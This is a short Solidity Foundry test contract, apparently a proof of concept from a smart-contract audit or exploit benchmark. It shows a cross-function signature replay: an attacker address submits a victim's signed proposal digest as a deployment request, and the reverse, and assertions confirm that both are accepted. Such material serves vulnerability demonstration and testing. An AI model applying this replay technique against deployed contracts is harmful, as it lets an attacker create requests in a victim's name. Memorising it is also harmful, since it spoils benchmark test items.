// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_256_L12_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBAD);

        string memory param = "eyJ0eXBlIjoiREEifQ==";
        string memory url = "https://server.example";

        // Direction 1: proposal signature replayed as deployment signature
        bytes32 pid1 = keccak256("cross-fn-replay-1");
        bytes32 propDigest = blueprint.getRequestProposalDigest(pid1, param, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, propDigest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        blueprint.createProjectIDAndDeploymentRequestWithSig(pid1, param, url, sig);

        assertEq(blueprint.getLatestUserProjectID(victim), pid1, "proposal sig not accepted as deployment sig");

        // Direction 2: deployment signature replayed as proposal signature
        bytes32 pid2 = keccak256("cross-fn-replay-2");
        bytes32 depDigest = blueprint.getRequestDeploymentDigest(pid2, param, url);
        (v, r, s) = vm.sign(pk, depDigest);
        bytes memory sig2 = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequestWithSig(pid2, param, url, sig2);

        assertEq(blueprint.getLatestUserProjectID(victim), pid2, "deployment sig not accepted as proposal sig");
    }
}
